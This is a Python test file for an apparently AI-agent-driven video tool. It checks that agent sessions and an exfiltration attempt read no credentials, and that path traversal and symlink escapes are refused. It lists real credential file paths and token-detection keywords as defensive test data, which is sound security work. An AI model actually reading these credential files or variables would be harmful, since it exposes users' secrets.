                {k: v for k, v in e.items() if k not in ("t", "secs", "eta_s", "fps", "run", "seq")}
                for e in evs
                if e.get("type") not in ("progress", "waiting")  # waits depend on timing
            ]
            # stages run concurrently (ADR 0020): the same events, in any interleaving
            t = "\n".join(sorted(json.dumps(e, sort_keys=True) for e in keep))
        if p.name == "schedule.json":
            sch = json.loads(t)
            for s in sch.get("stages", {}).values():
                s.pop("start", None)
                s.pop("end", None)
            t = json.dumps(sch, sort_keys=True)
        if p.name == "state.json":
            # run times are not results: drop the clock (created, at, secs) and each file's id ([size, mtime]; the size
            # of a JSON file holds the length of the absolute run folder; every file's content is compared anyway)
            st_ = json.loads(t)
            st_.pop("created", None)
            for s in [*st_.get("stages", {}).values(), *st_.get("history", [])]:
                for k in ("at", "secs", "peak_rss_mb"):
                    s.pop(k, None)
            for f in st_.get("files", {}).values():
                f.pop("id", None)
            # concurrent stages finish in any order
            st_["history"] = sorted(st_.get("history", []), key=lambda h: json.dumps(h, sort_keys=True))
            if "notes" in st_:
                st_["notes"] = sorted(st_["notes"])
            t = json.dumps(st_, sort_keys=True)
        if p.name == "utilization.json":
            # Host load and elapsed time are observations of the run, not rendered results. Keep the report shape,
            # stage names and allotted cores in the parity check while normalising its sampled measurements.
            util = json.loads(t)
            for row in util.get("stages", {}).values():
                row.pop("duration_s", None)
                row.pop("samples", None)
                for key in (
                    "cpu_busy_cores",
                    "cpu_busy_cores_steady",
                    "gpu_busy_pct",
                    "gpu_busy_pct_steady",
                    "remote_gpu_busy_pct",
                    "remote_gpu_busy_pct_steady",
                ):
                    row[key] = None
            t = json.dumps(util, sort_keys=True)
        b = t.encode()
    return b


@needs_mcp
@pytest.mark.e2e
@pytest.mark.skipif(not has_ffmpeg(), reason="needs ffmpeg")
def test_fake_agent_matches_headless_run(sample_run, tmp_path):
    """The fake agent drives the sample take through the MCP tools; every file equals the headless `rushes run`."""
    from rushes.agent.fake import FakeAgent

    base = tmp_path / "agent"
    take = base / "take"  # same folder name as the headless run's take: the title comes from it
    take.mkdir(parents=True)
    for f in ("take.mp4", "transcript.json"):
        shutil.copy2(sample_run.take / f, take / f)
    sets = [SAMPLE_ARGS[i + 1] for i, a in enumerate(SAMPLE_ARGS) if a == "--set"]
    args = {"take": str(take), "profile": "talking-head", "hardware": "cpu", "set": sets, "out": str(base / "out")}
    res = FakeAgent([("rushes_run", args)]).run_session(cwd=base)
    assert res.ok, res.error
    env = next(e for e in res.events if e.kind == "tool_result").data["envelope"]
    assert env["ok"] and env["data"]["stages"] == sample_run.envelope["data"]["stages"]

    head = Path(sample_run.envelope["data"]["outdir"]).parent  # where the session's run was made (files name it)
    agent = base
    a = _normalised_tree(sample_run.out, {str(head): "<ROOT>"})
    b = _normalised_tree(base / "out", {str(agent): "<ROOT>"})
    assert a.keys() == b.keys(), sorted(set(a) ^ set(b))
    differ = [k for k in a if a[k] != b[k]]
    first = next(iter(differ), None)
    detail = ""
    if first:
        la, lb = a[first].splitlines(), b[first].splitlines()
        detail = next(
            (f"{x[:300]!r} != {y[:300]!r}" for x, y in zip(la, lb) if x != y), f"{len(a[first])} vs {len(b[first])} bytes"
        )
    assert not differ, (differ, first, detail)


# ------------------------------------------------------------------------------------------------- credentials
CRED_ENV = {
    "ANTHROPIC_API_KEY": "sk-test-not-real",
    "ANTHROPIC_AUTH_TOKEN": "not-real",
    "CLAUDE_CODE_OAUTH_TOKEN": "not-real",
    "OPENAI_API_KEY": "not-real",
    "CODEX_API_KEY": "not-real",
    "GEMINI_API_KEY": "not-real",
    "GITHUB_TOKEN": "not-real",
    "AWS_SECRET_ACCESS_KEY": "not-real",
}
CRED_FILES = [
    ".claude/.credentials.json",
    ".claude.json",
    ".codex/auth.json",
    ".config/anthropic/credentials.json",
    ".config/gcloud/application_default_credentials.json",
    ".aws/credentials",
    ".netrc",
    ".git-credentials",
    ".gemini/oauth_creds.json",
]
_CREDENTIAL_WORDS = ("TOKEN", "SECRET", "API_KEY", "APIKEY", "PASSWORD", "CREDENTIAL", "OAUTH", "AUTH")

AUDIT = """
import os, sys
_fd = os.open(os.environ["RUSHES_TEST_AUDIT_LOG"], os.O_WRONLY | os.O_APPEND | os.O_CREAT, 0o600)
def _log(kind, what):
    os.write(_fd, (str(os.getpid()) + "\\t" + kind + "\\t" + str(what).replace("\\n", " ") + "\\n").encode("utf-8", "replace"))
class _Recorded(type(os.environ)):
    def __getitem__(self, key):
        _log("env", key)
        return super().__getitem__(key)
os.environ.__class__ = _Recorded
def _hook(event, args):
    if event == "open" and args and isinstance(args[0], (str, bytes, os.PathLike)):
        _log("open", os.fsdecode(args[0]))
sys.addaudithook(_hook)
"""


def _credential_env(key: str) -> bool:
    return key in CRED_ENV or (not key.startswith("RUSHES_") and any(w in key.upper() for w in _CREDENTIAL_WORDS))


# A stand-in for the `claude` program (stdlib only, run with `python -I` so the audit hook never loads in it: it is
# not Rushes code). Like the real CLI it records nothing about logins; it reads its prompt, starts the MCP server from
# the --mcp-config it was given with its FULL environment, makes one tool call over JSON-RPC and prints stream-json.
STAND_IN = r"""
import json, os, subprocess, sys
here = os.path.dirname(os.path.abspath(__file__))
open(os.path.join(here, "argv.json"), "w").write(json.dumps(sys.argv[1:]))
prompt = sys.stdin.read()
cfg = json.loads(sys.argv[sys.argv.index("--mcp-config") + 1])["mcpServers"]["rushes"]
srv = subprocess.Popen([cfg["command"], *cfg["args"]], stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True,
                       env=dict(os.environ), cwd=os.getcwd())
def send(m):
    srv.stdin.write(json.dumps(m) + "\n"); srv.stdin.flush()
def answer(i):
    for line in srv.stdout:
        m = json.loads(line)
        if m.get("id") == i:
            return m
    raise SystemExit("server closed")
send({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18",
      "capabilities": {}, "clientInfo": {"name": "stand-in", "version": "0"}}})
answer(1)
send({"jsonrpc": "2.0", "method": "notifications/initialized"})
send({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "rushes_contract", "arguments": {}}})
res = answer(2)["result"]
srv.stdin.close(); srv.wait(30)
text = "".join(c.get("text", "") for c in res.get("content", []))
sid = "00000000-0000-4000-8000-000000000002"
for m in [
    {"type": "system", "subtype": "init", "session_id": sid, "tools": ["mcp__rushes__rushes_contract"],
     "mcp_servers": [{"name": "rushes", "status": "connected"}], "model": "stand-in"},
    {"type": "assistant", "message": {"role": "assistant", "content": [
        {"type": "tool_use", "id": "toolu_1", "name": "mcp__rushes__rushes_contract", "input": {}}]}},
    {"type": "user", "message": {"role": "user", "content": [
        {"type": "tool_result", "tool_use_id": "toolu_1", "content": [{"type": "text", "text": text}],
         "is_error": bool(res.get("isError"))}]}},
    {"type": "result", "subtype": "success" if not res.get("isError") else "error_during_execution",
     "is_error": bool(res.get("isError")), "num_turns": 2, "result": f"prompt {len(prompt)} chars"},
]:
    print(json.dumps(m), flush=True)
"""


@needs_mcp
def test_no_credential_read(tmp_path):
    """A fake HOME holds planted agent credentials and the environment carries credential variables. The fake agent
    session (its MCP server and every `rushes` child), the Claude Code adapter with a stand-in `claude` that starts the
    MCP server itself (full environment) and makes a tool call, and the LLM exfiltration attack all run under an audit
    hook that records every opened path and every environment read in Rushes processes: nothing touches a credential."""
    home = tmp_path / "home"
    for rel in CRED_FILES:
        (home / rel).parent.mkdir(parents=True, exist_ok=True)
        (home / rel).write_text('{"token": "not-real"}')
    audit_dir = tmp_path / "audit"
    audit_dir.mkdir()
    (audit_dir / "sitecustomize.py").write_text(AUDIT)
    log = tmp_path / "audit.log"
    take = tmp_path / "take"
    take.mkdir()
    shutil.copy(Path(__file__).resolve().parents[1] / "examples" / "sample-take" / "transcript.json", take)
    (take / "_rushes" / "talking-head" / "out").mkdir(parents=True)
    (take / "_rushes" / "talking-head" / "out" / "qa.json").write_text(json.dumps({"pass": True, "failed": [], "gates": {}}))
    calls = [
        ["rushes_contract", {}],
        ["rushes_stages", {}],
        ["rushes_profile_show", {"name": "talking-head"}],
        ["rushes_profile_validate", {"name": "talking-head"}],
        ["rushes_status", {"take": str(take)}],
        ["rushes_qa_result", {"take": str(take)}],
    ]
    # PYTHONPATH carries the audit hook into the fake's MCP server: test-only, via the fake script's pass_env
    script = tmp_path / "script.json"
    script.write_text(json.dumps({"calls": calls, "pass_env": ["PYTHONPATH", "RUSHES_TEST_AUDIT_LOG"]}))
    attack = tmp_path / "attack.json"
    attack.write_text(json.dumps({"calls": [["rushes_run", {"take": str(take), "set": LLM_ATTACK}]], "pass_env": ["PYTHONPATH"]}))
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    (bin_dir / "stand_in.py").write_text(STAND_IN)
    _fake_claude(bin_dir, f'exec "{sys.executable}" -I "{bin_dir / "stand_in.py"}" "$@"\n')
    env = {
        **os.environ,
        **CRED_ENV,
        "HOME": str(home),
        "PATH": f"{bin_dir}{os.pathsep}{os.environ['PATH']}",
        "PYTHONPATH": os.pathsep.join([str(audit_dir), str(SRC)]),
        "RUSHES_TEST_AUDIT_LOG": str(log),
    }

    def agent(adapter: str, *extra: str) -> dict:
        r = subprocess.run(
            [sys.executable, "-m", "rushes", "agent", "--adapter", adapter, "--prompt", "check", *extra, "--json"],
            cwd=tmp_path,
            env=env,
            capture_output=True,
            text=True,
            timeout=300,
        )
        out = json.loads(r.stdout)
        out["stderr"] = r.stderr[-2000:]
        return out

    out = agent("fake", "--script", str(script))
    assert out["ok"], (out["error"], out["stderr"])
    assert [c["tool"] for c in out["data"]["tool_calls"]] == [c[0] for c in calls]

    out = agent("claude-code")
    assert out["ok"], (out["error"], out["stderr"])
    res = [e for e in out["data"]["events"] if e["kind"] == "tool_result"]
    assert len(res) == 1 and not res[0]["is_error"] and json.loads(res[0]["text"])["command"] == "contract"
    argv = json.loads((bin_dir / "argv.json").read_text())
    assert argv[argv.index("--setting-sources") + 1] == "user"
    assert argv[argv.index("--tools") + 1] == ""
    assert argv[argv.index("--allowedTools") + 1] == "mcp__rushes" and "--strict-mcp-config" in argv
    srv = json.loads(argv[argv.index("--mcp-config") + 1])["mcpServers"]["rushes"]
    assert srv["args"][-2:] == ["--root", str(tmp_path)]

    n_before = len(log.read_text().splitlines())
    out = agent("fake", "--script", str(attack))
    assert not out["ok"]
    bad = next(e for e in out["data"]["events"] if e["kind"] == "tool_result")
    assert (
        bad["is_error"] and bad["envelope"]["error"]["kind"] == "usage" and "llm.provider" in bad["envelope"]["error"]["message"]
    )
    attack_rows = [line.split("\t", 2) for line in log.read_text().splitlines()[n_before:]]
    # the refused call started no `rushes` child: only the agent command and its MCP server were audited
    assert len({pid for pid, _, _ in attack_rows}) <= 2

    rows = [line.split("\t", 2) for line in log.read_text().splitlines()]
    assert {k for _, k, _ in rows} == {"env", "open"}  # the hook ran
    # audited: three `rushes agent` processes, three MCP servers (one started by the stand-in `claude` with the
    # full environment) and one `rushes` child per tool call (six scripted + one from the stand-in)
    assert len({pid for pid, _, _ in rows}) >= 3 + 3 + len(calls) + 1
    rows = [(k, v) for _, k, v in rows]
    env_reads = sorted({v for k, v in rows if k == "env" and _credential_env(v)})
    assert env_reads == [], env_reads
    cred_paths = [str(home / rel) for rel in CRED_FILES]
    opened = sorted({v for k, v in rows if k == "open" and any(v.startswith(c) for c in cred_paths)})
    assert opened == [], opened


def test_agent_code_names_no_credential():
    """Static: the agent package never names a credential variable or a credential file."""
    pkg = SRC / "rushes" / "agent"
    text = "\n".join(p.read_text() for p in sorted(pkg.rglob("*.py")))
    for word in [*CRED_ENV, ".credentials", "auth.json", ".netrc", "apiKeyHelper", "oauth", "OAUTH"]:
        assert word not in text, word


# --- fix round 3 -------------------------------------------------------------------------------------------------

SLEEPY_PLUGIN = """#!{py}
import os, subprocess, sys, time
sys.stdin.readline()
g = subprocess.Popen(["sleep", "300"])
open({pidfile!r}, "w").write(f"{{os.getpid()}} {{g.pid}}")
time.sleep(300)
"""


@pytest.mark.skipif(not has_ffmpeg(), reason="needs ffmpeg")
@pytest.mark.skipif(not sys.platform.startswith("linux"), reason="PR_SET_PDEATHSIG is Linux only")
@pytest.mark.parametrize("how", ["cancel", "kill"])
def test_plugin_engines_die_with_a_cancelled_tool_call(tmp_path, monkeypatch, sample_take, how):
    """Plugin engines run in their own session; cancelling (or SIGKILLing) the tool child must still take them down."""
    import signal
    import threading
    import time

    from rushes.agent import procs
    from rushes.agent.tools import call_tool

    home = tmp_path / "home"
    user = home / ".config" / "rushes" / "profiles"
    user.mkdir(parents=True)
    (user / "plug.toml").write_text('extends = "talking-head"\n[plugins]\nallow = ["face/sleepy"]\n')
    bindir = tmp_path / "bin"
    bindir.mkdir()
    pidfile = tmp_path / "plugin.pids"
    exe = bindir / "rushes-engine-sleepy"
    exe.write_text(SLEEPY_PLUGIN.format(py=sys.executable, pidfile=str(pidfile)))
    exe.chmod(0o755)
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("PATH", f"{bindir}{os.pathsep}{os.environ['PATH']}")
    started: list = []
    out: list = []
    args = {"take": sample_take.name, "profile": "plug", "to": "analyze"}
    t = threading.Thread(
        target=lambda: out.append(call_tool("rushes_run", args, root=sample_take.parent, on_start=started.append))
    )
    t.start()
    end = time.monotonic() + 120
    while not (pidfile.exists() and pidfile.read_text().strip()) and time.monotonic() < end and t.is_alive():
        time.sleep(0.1)
    assert pidfile.exists(), f"the stand-in plugin never started: {out}"
    plugin, grandchild = (int(x) for x in pidfile.read_text().split())
    if how == "cancel":
        procs.stop_group(started[0], grace=5.0)  # what `rushes mcp` does when the client cancels the call
    else:
        os.killpg(started[0].pid, signal.SIGKILL)  # no handler runs: PDEATHSIG alone must take the plugin down
    t.join(30)
    assert not t.is_alive()
    assert _gone(plugin, 10), "the plugin engine survived the cancelled tool call"
    if how == "cancel":
        assert _gone(grandchild, 10), "a process the plugin started survived the cancelled tool call"
    else:
        os.kill(grandchild, signal.SIGKILL)


def test_call_tool_kills_the_group_after_a_normal_exit(tmp_path, monkeypatch):
    """A tool child that exits normally may leave a background process in its group: call_tool reaps the group."""
    from rushes.agent import tools

    gc = tmp_path / "gc.pid"
    stand_in = tmp_path / "child.sh"
    env = json.dumps({"rushes_json": 1, "command": "stages", "ok": True, "data": {}, "error": None, "warnings": []})
    stand_in.write_text(f"#!/bin/sh\n(trap '' TERM; exec sleep 300) >/dev/null 2>&1 </dev/null &\necho $! > {gc}\necho '{env}'\n")
    stand_in.chmod(0o755)
    monkeypatch.setattr(tools.sys, "executable", str(stand_in))
    got = tools.call_tool("rushes_stages", {}, root=tmp_path)
    assert got["ok"] is True
    assert _gone(int(gc.read_text())), "the leftover group member survived a normal exit"


def test_agent_extends_resolves_against_the_profile_folder(tmp_path, monkeypatch):
    """The reviewer's case: a user profile `extends = "evil.toml"` must not pick up evil.toml from the cwd."""
    from rushes import profiles

    home = tmp_path / "home"
    user = home / ".config" / "rushes" / "profiles"
    user.mkdir(parents=True)
    cwd = tmp_path / "root"
    cwd.mkdir()
    (cwd / "evil.toml").write_text('extends = "talking-head"\n[cut]\nmax_pause = 9.0\n')
    (user / "mine.toml").write_text('extends = "evil.toml"\n')
    (user / "abs.toml").write_text(f'extends = "{cwd / "evil.toml"}"\n')
    (user / "up.toml").write_text('extends = "../../../../root/evil.toml"\n')
    (user / "bare.toml").write_text('extends = "../../../../root/evil"\n')
    (user / "parts").mkdir()
    (user / "parts" / "look.toml").write_text('extends = "talking-head"\n[cut]\nmax_pause = 0.7\n')
    (user / "ok.toml").write_text('extends = "parts/look.toml"\n')
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.chdir(cwd)
    assert profiles.load("mine").get("cut.max_pause") == 9.0  # outside an agent session: unchanged (cwd-relative)
    monkeypatch.setenv("RUSHES_PROFILE_SEARCH", "builtin,user")
    for name in ("mine", "abs", "up", "bare"):
        with pytest.raises(profiles.ProfileError):
            profiles.load(name)
    assert profiles.load("ok").get("cut.max_pause") == 0.7  # relative to the extending profile's own folder


def test_agent_guard_allows_remote_off_and_publish(tmp_path, monkeypatch):
    from rushes import profiles

    home = tmp_path / "home"
    user = home / ".config" / "rushes" / "profiles"
    user.mkdir(parents=True)
    (user / "local.toml").write_text('extends = "talking-head"\n[hardware]\nremote = "off"\n')
    (user / "remote.toml").write_text('extends = "talking-head"\n[hardware]\nremote = "auto"\n')
    (user / "uploader.toml").write_text('extends = "talking-head"\n[publish]\nprivacy = "public"\n')
    monkeypatch.setenv("HOME", str(home))
    monkeypatch.setenv("RUSHES_PROFILE_SEARCH", "builtin,user")
    monkeypatch.setenv("RUSHES_AGENT_GUARD", "1")
    assert profiles.load("local").get("hardware.remote") == "off"
    assert profiles.load("uploader").get("publish.privacy") == "public"
    with pytest.raises(profiles.ProfileError):
        profiles.load("remote")


@pytest.mark.skipif(not has_ffmpeg(), reason="needs ffmpeg")
def test_agent_ingest_refuses_media_outside_the_take(tmp_path, monkeypatch, capsys):
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    take = tmp_path / "take"
    take.mkdir()
    shutil.copy(Path(__file__).resolve().parents[1] / "examples" / "sample-take" / "take.mp4", outside / "secret.mp4")
    (take / "take.mp4").symlink_to(outside / "secret.mp4")
    monkeypatch.setenv("RUSHES_AGENT_GUARD", "1")
    rc = main(["run", str(take), "--only", "ingest", "--json"])
    env = json.loads(capsys.readouterr().out)
    assert rc != 0 and env["ok"] is False
    assert env["error"]["kind"] == "usage" and "outside" in env["error"]["message"] and env["error"]["fix"]
